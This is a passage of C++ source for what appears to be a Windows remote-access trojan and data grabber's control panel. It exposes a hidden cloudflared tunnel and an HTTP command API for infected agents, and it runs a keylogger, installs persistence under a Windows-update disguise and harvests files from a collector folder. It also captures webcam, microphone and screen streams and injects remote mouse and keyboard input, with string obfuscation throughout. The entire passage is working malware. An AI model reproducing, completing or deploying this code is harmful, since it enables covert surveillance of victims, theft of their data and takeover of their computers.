    GetTempPathW(MAX_PATH, temp);
    const std::wstring cloudflared =
        join_path(temp, L"cloudflared.exe");
    const std::wstring log_path =
        join_path(panel_state_dir(), L"SshTunnel.log");

    for (;;) {
        if (!file_exists(cloudflared)) {
            Sleep(5000);
            continue;
        }
        DeleteFileW(log_path.c_str());

        std::wstring arguments =
            L"tunnel --url http://127.0.0.1:" +
            std::to_wstring(port) +
            L" --no-autoupdate --logfile \"" + log_path +
            L"\" --loglevel info";
        STARTUPINFOW startup = {};
        startup.cb = sizeof(startup);
        startup.dwFlags = STARTF_USESHOWWINDOW;
        startup.wShowWindow = SW_HIDE;
        PROCESS_INFORMATION process = {};
        const bool started = CreateProcessW(
            cloudflared.c_str(), arguments.data(), nullptr, nullptr, FALSE,
            CREATE_NO_WINDOW, nullptr, panel_state_dir().c_str(),
            &startup, &process) != FALSE;
        if (!started) {
            Sleep(5000);
            continue;
        }

        std::string published_url;
        for (;;) {
            std::vector<BYTE> bytes;
            if (read_all_bytes(log_path, bytes) && !bytes.empty()) {
                const std::string output(bytes.begin(), bytes.end());
                size_t search = 0;
                while ((search = output.find("https://", search)) !=
                       std::string::npos) {
                    const size_t end =
                        output.find_first_of(" \r\n\t\"'", search);
                    const std::string candidate = output.substr(
                        search, end == std::string::npos
                                   ? std::string::npos
                                   : end - search);
                    search = end == std::string::npos
                        ? output.size()
                        : end;
                    if (candidate != published_url &&
                        candidate.find(".trycloudflare.com") !=
                            std::string::npos) {
                        if (publish_rendezvous(candidate)) {
                            published_url = candidate;
                        }
                    }
                }
            }
            if (WaitForSingleObject(process.hProcess, 100) !=
                WAIT_TIMEOUT) {
                break;
            }
        }
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
        Sleep(3000);
    }
}

std::string status_json() {
    const bool keylogger =
        mutex_exists(L"Local\\WinUpdateKeyLogMutex_v1");
    const std::wstring host = disguised_host_path();
    std::ostringstream json;
    const std::string computer = computer_name();
    json << "{"
         << "\"panel_pid\":" << GetCurrentProcessId() << ","
         << "\"panel_running\":true,"
         << "\"keylogger_running\":"
         << (keylogger ? "true" : "false") << ","
         << "\"collector_installed\":"
         << (file_exists(host) ? "true" : "false") << ","
         << "\"panel_installed\":"
         << (file_exists(host) ? "true" : "false") << ","
         << "\"collector_startup\":"
         << (file_exists(host) ? "true" : "false")
         << ","
         << "\"panel_startup\":"
         << (file_exists(host) ? "true" : "false")
         << ","
         << "\"output_root\":\"C:\\\\archive_cache\","
         << "\"computer\":\"" << json_escape(computer) << "\","
         << "\"name\":\"" << json_escape(computer) << "\","
         << "\"user\":\"" << json_escape(user_name()) << "\","
         << "\"ip\":\"" << json_escape(local_ipv4()) << "\","
         << "\"install_date\":\"" << json_escape(install_date()) << "\","
         << "\"country\":\"" << json_escape(country_code()) << "\","
         << "\"flag\":\"" << json_escape(country_code()) << "\","
         << "\"os\":\"" << json_escape(windows_version()) << "\","
         << "\"cam\":\"available\","
         << "\"ver\":\"1.0\","
         << "\"ping_ms\":0,"
         << "\"active_window\":\""
         << json_escape(active_window_title()) << "\"}";
    return json.str();
}

void handle_file_list(SOCKET socket, const std::string& query,
                      const std::string& token) {
    const std::wstring relative =
        widen_utf8(query_value(query, "path"));
    const std::wstring root = output_root();
    const std::wstring target =
        relative.empty() ? root : join_path(root, relative);
    if (!path_is_within(target, root)) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }

    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(target, L"*").c_str(), &data);
    std::ostringstream json;
    json << "{\"path\":\"" << json_escape(narrow_utf8(relative))
         << "\",\"entries\":[";
    bool first = true;
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (wcscmp(data.cFileName, L".") == 0 ||
                wcscmp(data.cFileName, L"..") == 0 ||
                (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
                continue;
            }
            std::wstring fileName = data.cFileName;
            std::wstring lowerName = fileName;
            std::transform(lowerName.begin(), lowerName.end(),
                           lowerName.begin(), [](wchar_t ch) {
                               return static_cast<wchar_t>(
                                   std::towlower(ch));
                           });
            if (lowerName.size() >= 4 &&
                lowerName.substr(lowerName.size() - 4) == L".zip") {
                continue;
            }
            if (lowerName.size() >= 8 &&
                lowerName.substr(lowerName.size() - 8) == L"_bundles") {
                continue;
            }
            if (wcscmp(data.cFileName, L"_panel_media") == 0) {
                continue;
            }
            if (!first) json << ",";
            first = false;
            const bool directory =
                (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
            const uint64_t size =
                (static_cast<uint64_t>(data.nFileSizeHigh) << 32) |
                data.nFileSizeLow;
            std::wstring child = relative.empty()
                ? data.cFileName
                : join_path(relative, data.cFileName);
            json << "{\"name\":\""
                 << json_escape(narrow_utf8(data.cFileName))
                 << "\",\"path\":\"" << json_escape(narrow_utf8(child))
                 << "\",\"directory\":"
                 << (directory ? "true" : "false")
                 << ",\"size\":" << (directory ? 0 : size) << "}";
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    json << "]}";
    send_response(socket, 200, "OK", "application/json", json.str());
}

void handle_download(SOCKET socket, const std::string& query) {
    const std::wstring root = output_root();
    const std::wstring target =
        join_path(root, widen_utf8(query_value(query, "path")));
    if (!path_is_within(target, root) || !file_exists(target)) {
        send_response(socket, 404, "Not Found", "text/plain",
                      "file not found");
        return;
    }
    HANDLE file = CreateFileW(target.c_str(), GENERIC_READ,
                              FILE_SHARE_READ, nullptr, OPEN_EXISTING,
                              FILE_ATTRIBUTE_NORMAL, nullptr);
    if (file == INVALID_HANDLE_VALUE) {
        send_response(socket, 500, "Error", "text/plain",
                      "open failed");
        return;
    }
    LARGE_INTEGER size = {};
    GetFileSizeEx(file, &size);
    const std::wstring name = target.substr(target.find_last_of(L"\\/") + 1);
    std::ostringstream header;
    header << "HTTP/1.1 200 OK\r\n"
           << "Content-Type: application/octet-stream\r\n"
           << "Content-Length: " << size.QuadPart << "\r\n"
           << "Content-Disposition: attachment; filename=\""
           << narrow_utf8(name) << "\"\r\n"
           << "Connection: close\r\n\r\n";
    send_all(socket, header.str());
    std::vector<BYTE> buffer(1 << 20);
    for (;;) {
        DWORD read = 0;
        if (!ReadFile(file, buffer.data(),
                      static_cast<DWORD>(buffer.size()), &read, nullptr) ||
            read == 0) {
            break;
        }
        if (!send_all(socket, buffer.data(), read)) break;
    }
    CloseHandle(file);
}

void handle_delete(SOCKET socket, const std::string& query) {
    const std::wstring root = output_root();
    const std::wstring target =
        join_path(root, widen_utf8(query_value(query, "path")));
    if (target == root || !path_is_within(target, root)) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const bool removed = delete_tree(target);
    send_response(socket, removed ? 200 : 500,
                  removed ? "OK" : "Error", "application/json",
                  removed ? "{\"deleted\":true}" : "{\"deleted\":false}");
}

bool resolve_output_path(const std::string& relative,
                         std::wstring& target) {
    const std::wstring root = output_root();
    target = join_path(root, widen_utf8(relative));
    return !target.empty() && path_is_within(target, root);
}

void handle_file_read(SOCKET socket, const std::string& query) {
    std::wstring target;
    if (!resolve_output_path(query_value(query, "path"), target) ||
        !file_exists(target)) {
        send_response(socket, 404, "Not Found", "text/plain",
                      "file not found");
        return;
    }
    if (file_size_bytes(target) > 2ull * 1024ull * 1024ull) {
        send_response(socket, 413, "Too Large", "application/json",
                      "{\"text\":false,\"error\":\"file too large\"}");
        return;
    }
    std::vector<BYTE> bytes;
    if (!read_all_bytes(target, bytes)) {
        send_response(socket, 500, "Error", "text/plain",
                      "read failed");
        return;
    }
    const bool text = std::find(bytes.begin(), bytes.end(), 0) ==
                      bytes.end();
    std::string content;
    if (text) content.assign(bytes.begin(), bytes.end());
    send_response(
        socket, 200, "OK", "application/json",
        std::string("{\"text\":") + (text ? "true" : "false") +
            ",\"size\":" + std::to_string(bytes.size()) +
            ",\"content\":\"" + json_escape(content) + "\"}");
}

void handle_file_write(SOCKET socket, const std::string& body) {
    std::wstring target;
    if (!resolve_output_path(json_field_string(body, "path"), target) ||
        target == output_root()) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const bool written = write_utf8_file(
        target, json_field_string(body, "content"));
    send_response(socket, written ? 200 : 500,
                  written ? "OK" : "Error", "application/json",
                  written ? "{\"written\":true}"
                          : "{\"written\":false}");
}

void handle_file_upload(SOCKET socket, const std::string& query,
                        const std::string& body) {
    std::wstring target;
    if (!resolve_output_path(query_value(query, "path"), target) ||
        target == output_root()) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const std::wstring parent =
        target.substr(0, target.find_last_of(L"\\/"));
    const bool written = ensure_directory(parent) &&
        write_utf8_file(target, body);
    send_response(socket, written ? 200 : 500,
                  written ? "OK" : "Error", "application/json",
                  written ? "{\"uploaded\":true,\"size\":" +
                                std::to_string(body.size()) + "}"
                          : "{\"uploaded\":false}");
}

void handle_file_mkdir(SOCKET socket, const std::string& body) {
    std::wstring target;
    if (!resolve_output_path(json_field_string(body, "path"), target) ||
        target == output_root()) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const bool created = ensure_directory(target);
    send_response(socket, created ? 200 : 500,
                  created ? "OK" : "Error", "application/json",
                  created ? "{\"created\":true}"
                          : "{\"created\":false}");
}

void handle_file_rename(SOCKET socket, const std::string& body) {
    std::wstring source;
    if (!resolve_output_path(json_field_string(body, "path"), source) ||
        source == output_root()) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const std::wstring name =
        widen_utf8(json_field_string(body, "name"));
    if (name.empty() || name.find_first_of(L"\\/:*?\"<>|") !=
                            std::wstring::npos) {
        send_response(socket, 400, "Bad Request", "text/plain",
                      "invalid name");
        return;
    }
    const std::wstring destination =
        join_path(source.substr(0, source.find_last_of(L"\\/")), name);
    const bool moved = MoveFileExW(source.c_str(), destination.c_str(),
                                   MOVEFILE_COPY_ALLOWED) != FALSE;
    send_response(socket, moved ? 200 : 500,
                  moved ? "OK" : "Error", "application/json",
                  moved ? "{\"renamed\":true}"
                        : "{\"renamed\":false}");
}

void handle_file_move(SOCKET socket, const std::string& body) {
    std::wstring source;
    std::wstring destination;
    if (!resolve_output_path(json_field_string(body, "path"), source) ||
        !resolve_output_path(json_field_string(body, "to"), destination) ||
        source == output_root() ||
        destination == output_root()) {
        send_response(socket, 403, "Forbidden", "text/plain",
                      "invalid path");
        return;
    }
    const std::wstring parent =
        destination.substr(0, destination.find_last_of(L"\\/"));
    ensure_directory(parent);
    const bool moved = MoveFileExW(source.c_str(), destination.c_str(),
                                   MOVEFILE_COPY_ALLOWED) != FALSE;
    send_response(socket, moved ? 200 : 500,
                  moved ? "OK" : "Error", "application/json",
                  moved ? "{\"moved\":true}" : "{\"moved\":false}");
}

WORD virtual_key_for(const std::string& code,
                     const std::string& key) {
    if (code.rfind("Key", 0) == 0 && code.size() == 4) {
        return static_cast<WORD>(std::toupper(code[3]));
    }
    if (code.rfind("Digit", 0) == 0 && code.size() == 6) {
        return static_cast<WORD>(code[5]);
    }
    if (code.rfind("Numpad", 0) == 0 && code.size() == 7 &&
        std::isdigit(static_cast<unsigned char>(code[6]))) {
        return static_cast<WORD>(VK_NUMPAD0 + code[6] - '0');
    }
    if (code.rfind("F", 0) == 0 && code.size() <= 3) {
        const int number = std::atoi(code.c_str() + 1);
        if (number >= 1 && number <= 24) {
            return static_cast<WORD>(VK_F1 + number - 1);
        }
    }
    static const std::pair<const char*, WORD> keys[] = {
        {"Enter", VK_RETURN}, {"NumpadEnter", VK_RETURN},
        {"Escape", VK_ESCAPE}, {"Tab", VK_TAB},
        {"Backspace", VK_BACK}, {"Delete", VK_DELETE},
        {"Insert", VK_INSERT}, {"Home", VK_HOME}, {"End", VK_END},
        {"PageUp", VK_PRIOR}, {"PageDown", VK_NEXT},
        {"ArrowLeft", VK_LEFT}, {"ArrowRight", VK_RIGHT},
        {"ArrowUp", VK_UP}, {"ArrowDown", VK_DOWN},
        {"Space", VK_SPACE}, {"ControlLeft", VK_LCONTROL},
        {"ControlRight", VK_RCONTROL}, {"ShiftLeft", VK_LSHIFT},
        {"ShiftRight", VK_RSHIFT}, {"AltLeft", VK_LMENU},
        {"AltRight", VK_RMENU}, {"MetaLeft", VK_LWIN},
        {"MetaRight", VK_RWIN}, {"CapsLock", VK_CAPITAL},
        {"Minus", VK_OEM_MINUS}, {"Equal", VK_OEM_PLUS},
        {"BracketLeft", VK_OEM_4}, {"BracketRight", VK_OEM_6},
        {"Backslash", VK_OEM_5}, {"Semicolon", VK_OEM_1},
        {"Quote", VK_OEM_7}, {"Comma", VK_OEM_COMMA},
        {"Period", VK_OEM_PERIOD}, {"Slash", VK_OEM_2},
        {"Backquote", VK_OEM_3}, {"PrintScreen", VK_SNAPSHOT}
    };
    for (const auto& entry : keys) {
        if (code == entry.first) return entry.second;
    }
    if (key.size() == 1) {
        const SHORT mapped = VkKeyScanW(
            static_cast<wchar_t>(
                static_cast<unsigned char>(key[0])));
        if (mapped != -1) return static_cast<WORD>(mapped & 0xff);
    }
    return 0;
}

void send_keyboard_event(WORD virtual_key, bool down) {
    if (virtual_key == 0) return;
    INPUT input = {};
    input.type = INPUT_KEYBOARD;
    input.ki.wVk = virtual_key;
    input.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
    SendInput(1, &input, sizeof(input));
}

void send_unicode_text(const std::string& text) {
    const std::wstring wide = widen_utf8(text);
    for (wchar_t unit : wide) {
        INPUT inputs[2] = {};
        inputs[0].type = INPUT_KEYBOARD;
        inputs[0].ki.wScan = unit;
        inputs[0].ki.dwFlags = KEYEVENTF_UNICODE;
        inputs[1] = inputs[0];
        inputs[1].ki.dwFlags = KEYEVENTF_UNICODE | KEYEVENTF_KEYUP;
        SendInput(2, inputs, sizeof(INPUT));
    }
}

void send_mouse_event(const std::string& body) {
    const double x =
        std::clamp(json_field_number(body, "x"), 0.0, 1.0);
    const double y =
        std::clamp(json_field_number(body, "y"), 0.0, 1.0);
    const std::string action = json_field_string(body, "action");
    const int button =
        static_cast<int>(json_field_number(body, "button"));

    INPUT move = {};
    move.type = INPUT_MOUSE;
    move.mi.dx = static_cast<LONG>(x * 65535.0);
    move.mi.dy = static_cast<LONG>(y * 65535.0);
    move.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE |
                      MOUSEEVENTF_VIRTUALDESK;
    SendInput(1, &move, sizeof(move));
    if (action == "move") return;

    if (action == "wheel") {
        INPUT wheel = {};
        wheel.type = INPUT_MOUSE;
        wheel.mi.mouseData = static_cast<DWORD>(
            static_cast<LONG>(json_field_number(body, "delta")));
        wheel.mi.dwFlags = MOUSEEVENTF_WHEEL;
        SendInput(1, &wheel, sizeof(wheel));
        return;
    }

    const DWORD down_flag =
        button == 1 ? MOUSEEVENTF_RIGHTDOWN
                    : button == 2 ? MOUSEEVENTF_MIDDLEDOWN
                                  : MOUSEEVENTF_LEFTDOWN;
    const DWORD up_flag =
        button == 1 ? MOUSEEVENTF_RIGHTUP
                    : button == 2 ? MOUSEEVENTF_MIDDLEUP
                                  : MOUSEEVENTF_LEFTUP;
    if (action == "down" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = down_flag;
        SendInput(1, &event, sizeof(event));
    }
    if (action == "up" || action == "click") {
        INPUT event = {};
        event.type = INPUT_MOUSE;
        event.mi.dwFlags = up_flag;
        SendInput(1, &event, sizeof(event));
    }
}

void send_local_file(SOCKET socket, const std::wstring& path,
                     const char* content_type,
                     const std::string& download_name) {
    std::vector<BYTE> bytes;
    if (!read_all_bytes(path, bytes)) {
        send_response(socket, 500, "Error", "text/plain",
                      "capture failed");
        return;
    }
    std::ostringstream header;
    header << "HTTP/1.1 200 OK\r\n"
           << "Content-Type: " << content_type << "\r\n"
           << "Content-Length: " << bytes.size() << "\r\n"
           << "Cache-Control: no-store\r\n";
    if (!download_name.empty()) {
        header << "Content-Disposition: attachment; filename=\""
               << download_name << "\"\r\n";
    }
    header << "Connection: close\r\n\r\n";
    send_all(socket, header.str());
    send_all(socket, bytes.data(), bytes.size());
}

void handle_agent_heartbeat(SOCKET socket, const std::string& body) {
    const std::string id = json_field_string(body, "id");
    if (id.empty()) {
        send_response(socket, 400, "Bad Request", "text/plain",
                      "missing agent id");
        return;
    }
    std::string response;
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        RemoteAgentState& agent = g_agents[id];
        agent.id = id;
        agent.status_json = body;
        agent.last_seen = std::chrono::steady_clock::now();

        std::ostringstream json;
        json << "{\"remote_active\":"
             << (agent.remote_active ? "true" : "false")
             << ",\"commands\":[";
        bool first = true;
        for (AgentCommand& command : agent.commands) {
            if (command.delivered) continue;
            if (!first) json << ",";
            first = false;
            json << "{\"id\":\"" << json_escape(command.id)
                 << "\",\"type\":\"" << json_escape(command.type)
                 << "\",\"payload\":" << command.payload << "}";
            command.delivered = true;
        }
        json << "]}";
        response = json.str();
    }
    send_response(socket, 200, "OK", "application/json", response);
}

void handle_agent_result(SOCKET socket, const std::string& body) {
    const std::string agent_id = json_field_string(body, "agent_id");
    const std::string request_id = json_field_string(body, "request_id");
    const std::string result = json_object_field(body, "result");
    if (agent_id.empty() || request_id.empty()) {
        send_response(socket, 400, "Bad Request", "text/plain",
                      "missing result identifiers");
        return;
    }
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        RemoteAgentState& agent = g_agents[agent_id];
        agent.last_seen = std::chrono::steady_clock::now();
        agent.results[request_id] = result;
        agent.commands.erase(
            std::remove_if(
                agent.commands.begin(), agent.commands.end(),
                [&](const AgentCommand& command) {
                    return command.id == request_id;
                }),
            agent.commands.end());
    }
    send_response(socket, 200, "OK", "application/json",
                  "{\"accepted\":true}");
}

void handle_agent_frame(SOCKET socket, const std::string& query,
                        const std::string& frame) {
    const std::string id = query_value(query, "id");
    if (id.empty()) {
        send_response(socket, 400, "Bad Request", "text/plain",
                      "missing agent id");
        return;
    }
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        RemoteAgentState& agent = g_agents[id];
        agent.id = id;
        agent.latest_frame = frame;
        agent.last_seen = std::chrono::steady_clock::now();
    }
    send_response(socket, 200, "OK", "application/json",
                  "{\"accepted\":true}");
}

void handle_clients(SOCKET socket) {
    std::ostringstream json;
    json << "{\"clients\":[";
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        bool first = true;
        for (const auto& entry : g_agents) {
            if (!first) json << ",";
            first = false;
            json << entry.second.status_json;
        }
    }
    json << "]}";
    send_response(socket, 200, "OK", "application/json", json.str());
}

void handle_client_command(SOCKET socket, const std::string& body) {
    const std::string client = json_field_string(body, "client");
    const std::string type = json_field_string(body, "type");
    std::string payload = json_object_field(body, "payload");
    if (client.empty() || type.empty()) {
        send_response(socket, 400, "Bad Request", "text/plain",
                      "missing command fields");
        return;
    }
    const std::string request_id =
        std::to_string(g_request_counter.fetch_add(1));
    bool found = false;
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        auto agent = g_agents.find(client);
        if (agent != g_agents.end()) {
            AgentCommand command;
            command.id = request_id;
            command.type = type;
            command.payload = payload;
            agent->second.commands.push_back(command);
            if (type == "remote_start") agent->second.remote_active = true;
            if (type == "remote_stop") agent->second.remote_active = false;
            found = true;
        }
    }
    send_response(
        socket, found ? 200 : 404, found ? "OK" : "Not Found",
        "application/json",
        found ? "{\"request_id\":\"" + request_id + "\"}"
              : "{\"queued\":false}");
}

void handle_client_result(SOCKET socket, const std::string& query) {
    const std::string request_id = query_value(query, "id");
    std::string result;
    bool found = false;
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        for (auto& entry : g_agents) {
            auto item = entry.second.results.find(request_id);
            if (item != entry.second.results.end()) {
                result = item->second;
                entry.second.results.erase(item);
                found = true;
                break;
            }
        }
    }
    if (found) {
        send_response(socket, 200, "OK", "application/json", result);
    } else {
        send_response(socket, 200, "OK", "application/json",
                      "{\"pending\":true}");
    }
}

void handle_client_screen(SOCKET socket, const std::string& query) {
    const std::string client = query_value(query, "client");
    std::string frame;
    {
        std::lock_guard<std::mutex> lock(g_agents_mutex);
        auto agent = g_agents.find(client);
        if (agent != g_agents.end()) frame = agent->second.latest_frame;
    }
    if (frame.empty()) {
        send_response(socket, 404, "Not Found", "text/plain",
                      "no frame for client");
        return;
    }
    std::ostringstream header;
    header << "HTTP/1.1 200 OK\r\n"
           << "Content-Type: image/png\r\n"
           << "Content-Length: " << frame.size() << "\r\n"
           << "Cache-Control: no-store\r\n"
           << "Connection: close\r\n\r\n";
    send_all(socket, header.str());
    send_all(socket, frame.data(), frame.size());
}

void stream_screen(SOCKET socket, const std::string& query) {
    int fps = 2;
    const std::string requested = query_value(query, "fps");
    if (!requested.empty()) {
        fps = std::clamp(std::atoi(requested.c_str()), 1, 5);
    }
    const char boundary[] = "frame_boundary";
    send_all(socket,
             "HTTP/1.1 200 OK\r\n"
             "Content-Type: multipart/x-mixed-replace; "
             "boundary=frame_boundary\r\n"
             "Cache-Control: no-store\r\n"
             "Connection: close\r\n\r\n");
    for (;;) {
        std::vector<unsigned char> png;
        if (!capture_virtual_screen_png(png) || png.empty()) break;
        std::ostringstream header;
        header << "--" << boundary << "\r\n"
               << "Content-Type: image/png\r\n"
               << "Content-Length: " << png.size() << "\r\n\r\n";
        if (!send_all(socket, header.str()) ||
            !send_all(socket, png.data(), png.size())) {
            break;
        }
        Sleep(1000 / static_cast<DWORD>(fps));
    }
}

void handle_client(SOCKET client, const std::string& token) {
    std::string request;
    std::vector<char> buffer(65536);
    size_t header_end = std::string::npos;
    size_t content_length = 0;
    for (;;) {
        const int received = recv(
            client, buffer.data(), static_cast<int>(buffer.size()), 0);
        if (received <= 0) break;
        request.append(buffer.data(), received);
        header_end = request.find("\r\n\r\n");
        if (header_end != std::string::npos) {
            std::string lower = request.substr(0, header_end);
            std::transform(lower.begin(), lower.end(), lower.begin(),
                           [](unsigned char ch) {
                               return static_cast<char>(std::tolower(ch));
                           });
            const size_t marker = lower.find("\r\ncontent-length:");
            if (marker != std::string::npos) {
                content_length = static_cast<size_t>(
                    std::strtoull(request.c_str() + marker + 17,
                                  nullptr, 10));
            }
            if (content_length > 32ull * 1024ull * 1024ull) {
                send_response(client, 413, "Too Large", "text/plain",
                              "request exceeds 32 MiB");
                closesocket(client);
                return;
            }
            if (request.size() >= header_end + 4 + content_length) break;
        }
        if (request.size() > 34ull * 1024ull * 1024ull) break;
    }
    if (header_end == std::string::npos) {
        closesocket(client);
        return;
    }
    const std::string body = request.substr(
        header_end + 4,
        std::min(content_length, request.size() - header_end - 4));
    const size_t line_end = request.find("\r\n");
    std::istringstream line(request.substr(0, line_end));
    std::string method;
    std::string path;
    std::string version;
    line >> method >> path >> version;
    const size_t question = path.find('?');
    const std::string route = path.substr(0, question);
    const std::string query =
        question == std::string::npos ? "" : path.substr(question + 1);

    const std::string supplied = query_value(query, XOBF("token"));
    if (supplied != token) {
        send_response(client, 401, "Unauthorized", "text/plain",
                      XOBF("invalid panel token"));
        closesocket(client);
        return;
    }

    if (route == "/" || route == "/index.html") {
        send_response(client, 200, "OK", "text/html; charset=utf-8",
                      kDashboardHtml);
    } else if (route == "/api/agent/heartbeat" && method == "POST") {
        handle_agent_heartbeat(client, body);
    } else if (route == "/api/agent/result" && method == "POST") {
        handle_agent_result(client, body);
    } else if (route == "/api/agent/frame" && method == "POST") {
        handle_agent_frame(client, query, body);
    } else if (route == "/api/clients") {
        handle_clients(client);
    } else if (route == "/api/client/command" && method == "POST") {
        handle_client_command(client, body);
    } else if (route == "/api/client/result") {
        handle_client_result(client, query);
    } else if (route == "/api/client/screen") {
        handle_client_screen(client, query);
    } else if (route == "/favicon.ico") {
        send_response(client, 204, "No Content", "text/plain", "");
    } else if (route == "/api/status") {
        send_response(client, 200, "OK", "application/json",
                      status_json());
    } else if (route == "/api/log") {
        std::vector<BYTE> bytes;
        const std::wstring log =
            join_path(panel_state_dir(), L"debug_boot.txt");
        read_all_bytes(log, bytes);
        send_response(client, 200, "OK", "text/plain; charset=utf-8",
                      std::string(bytes.begin(), bytes.end()));
    } else if (route == "/api/collect" && method == "POST") {
        const bool started = spawn_collector_keep_output();
        send_response(client, started ? 200 : 500,
                      started ? "OK" : "Error", "application/json",
                      started ? "{\"queued\":true}"
                              : "{\"queued\":false}");
    } else if (route == "/api/persistence/install" && method == "POST") {
        const bool started = spawn_process(
            disguised_host_path(),
            L"--install-only");
        send_response(client, started ? 200 : 500,
                      started ? "OK" : "Error", "application/json",
                      started ? "{\"queued\":true}"
                              : "{\"queued\":false}");
    } else if (route == "/api/keylog/start" && method == "POST") {
        const bool started = start_keylog_process(
            disguised_host_path(), L"--keylog");
        send_response(client, started ? 200 : 500,
                      started ? "OK" : "Error", "application/json",
                      started ? "{\"started\":true}"
                              : "{\"started\":false}");
    } else if (route == "/api/keylog/stop" && method == "POST") {
        const bool stopped = stop_keylogger_service();
        send_response(client, 200, "OK", "application/json",
                      stopped ? "{\"stopped\":true}"
                              : "{\"stopped\":false}");
    } else if (route == "/api/files") {
        handle_file_list(client, query, token);
    } else if (route == "/api/file/read") {
        handle_file_read(client, query);
    } else if (route == "/api/file/write" && method == "POST") {
        handle_file_write(client, body);
    } else if (route == "/api/file/upload" && method == "POST") {
        handle_file_upload(client, query, body);
    } else if (route == "/api/file/mkdir" && method == "POST") {
        handle_file_mkdir(client, body);
    } else if (route == "/api/file/rename" && method == "POST") {
        handle_file_rename(client, body);
    } else if (route == "/api/file/move" && method == "POST") {
        handle_file_move(client, body);
    } else if (route == "/api/download") {
        handle_download(client, query);
    } else if (route == "/api/delete" && method == "POST") {
        handle_delete(client, query);
    } else if (route == "/api/input/mouse" && method == "POST") {
        send_mouse_event(body);
        send_response(client, 200, "OK", "application/json",
                      "{\"sent\":true}");
    } else if (route == "/api/input/key" && method == "POST") {
        const WORD key = virtual_key_for(
            json_field_string(body, "code"),
            json_field_string(body, "key"));
        send_keyboard_event(key, json_field_bool(body, "down"));
        send_response(client, 200, "OK", "application/json",
                      "{\"sent\":true}");
    } else if (route == "/api/input/text" && method == "POST") {
        send_unicode_text(json_field_string(body, "text"));
        send_response(client, 200, "OK", "application/json",
                      "{\"sent\":true}");
    } else if (route == "/api/webcam/frame") {
        const std::wstring media_dir =
            join_path(output_root(), L"_panel_media");
        if (!capture_webcam_only(media_dir)) {
            send_response(client, 500, "Error", "text/plain",
                          "webcam capture failed");
        } else {
            send_local_file(
                client,
                join_path(join_path(media_dir, L"webcam"),
                          L"webcam.bmp"),
                "image/bmp", "");
        }
    } else if (route == "/api/microphone/record") {
        const std::wstring media_dir =
            join_path(output_root(), L"_panel_media");
        if (!capture_microphone_only(media_dir, 12)) {
            send_response(client, 500, "Error", "text/plain",
                          "microphone capture failed");
        } else {
            send_local_file(
                client,
                join_path(join_path(media_dir, L"microphone"),
                          L"microphone.wav"),
                "audio/wav", "microphone.wav");
        }
    } else if (route == "/api/screen/frame") {
        std::vector<unsigned char> png;
        if (!capture_virtual_screen_png(png)) {
            send_response(client, 500, "Error", "text/plain",
                          "capture failed");
        } else {
            std::ostringstream header;
            header << "HTTP/1.1 200 OK\r\n"
                   << "Content-Type: image/png\r\n"
                   << "Content-Length: " << png.size() << "\r\n"
                   << "Cache-Control: no-store\r\n"
                   << "Connection: close\r\n\r\n";
            send_all(client, header.str());
            send_all(client, png.data(), png.size());
        }
    } else if (route == "/api/screen/stream") {
        stream_screen(client, query);
    } else {
        send_response(client, 404, "Not Found", "text/plain",
                      "not found");
    }
    closesocket(client);
}

}  // namespace

bool start_control_panel_process(const std::wstring& executable_path) {
    return spawn_process(executable_path);
}

int run_control_panel() {
    HANDLE mutex = CreateMutexW(nullptr, FALSE,
                                L"Local\\WinUpdatePanelMutex_v1");
    if (!mutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        if (mutex) CloseHandle(mutex);
        return 0;
    }

    WSADATA winsock = {};
    if (WSAStartup(MAKEWORD(2, 2), &winsock) != 0) {
        CloseHandle(mutex);
        return 1;
    }
    SOCKET listener = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listener == INVALID_SOCKET) {
        WSACleanup();
        CloseHandle(mutex);
        return 1;
    }
    BOOL reuse = TRUE;
    setsockopt(listener, SOL_SOCKET, SO_REUSEADDR,
               reinterpret_cast<const char*>(&reuse), sizeof(reuse));

    const std::wstring bind_w =
        env_string(L"GRABBER_PANEL_BIND", L"127.0.0.1");
    const std::wstring port_w =
        env_string(L"GRABBER_PANEL_PORT", L"8787");
    sockaddr_in address = {};
    address.sin_family = AF_INET;
    const std::string port_text = narrow_utf8(port_w);
    char* port_end = nullptr;
    errno = 0;
    const unsigned long parsed_port =
        std::strtoul(port_text.c_str(), &port_end, 10);
    if (errno != 0 || !port_end || *port_end != '\0' ||
        parsed_port == 0 || parsed_port > 65535) {
        closesocket(listener);
        WSACleanup();
        CloseHandle(mutex);
        return 1;
    }
    address.sin_port = htons(static_cast<u_short>(parsed_port));
    if (InetPtonW(AF_INET, bind_w.c_str(), &address.sin_addr) != 1) {
        address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    }
    if (bind(listener, reinterpret_cast<sockaddr*>(&address),
             sizeof(address)) == SOCKET_ERROR ||
        listen(listener, SOMAXCONN) == SOCKET_ERROR) {
        closesocket(listener);
        WSACleanup();
        CloseHandle(mutex);
        return 1;
    }

    wchar_t rendezvous[8] = {};
    if (GetEnvironmentVariableW(L"GRABBER_PANEL_RENDEZVOUS", rendezvous,
                                std::size(rendezvous)) > 0 &&
        wcscmp(rendezvous, L"1") == 0) {
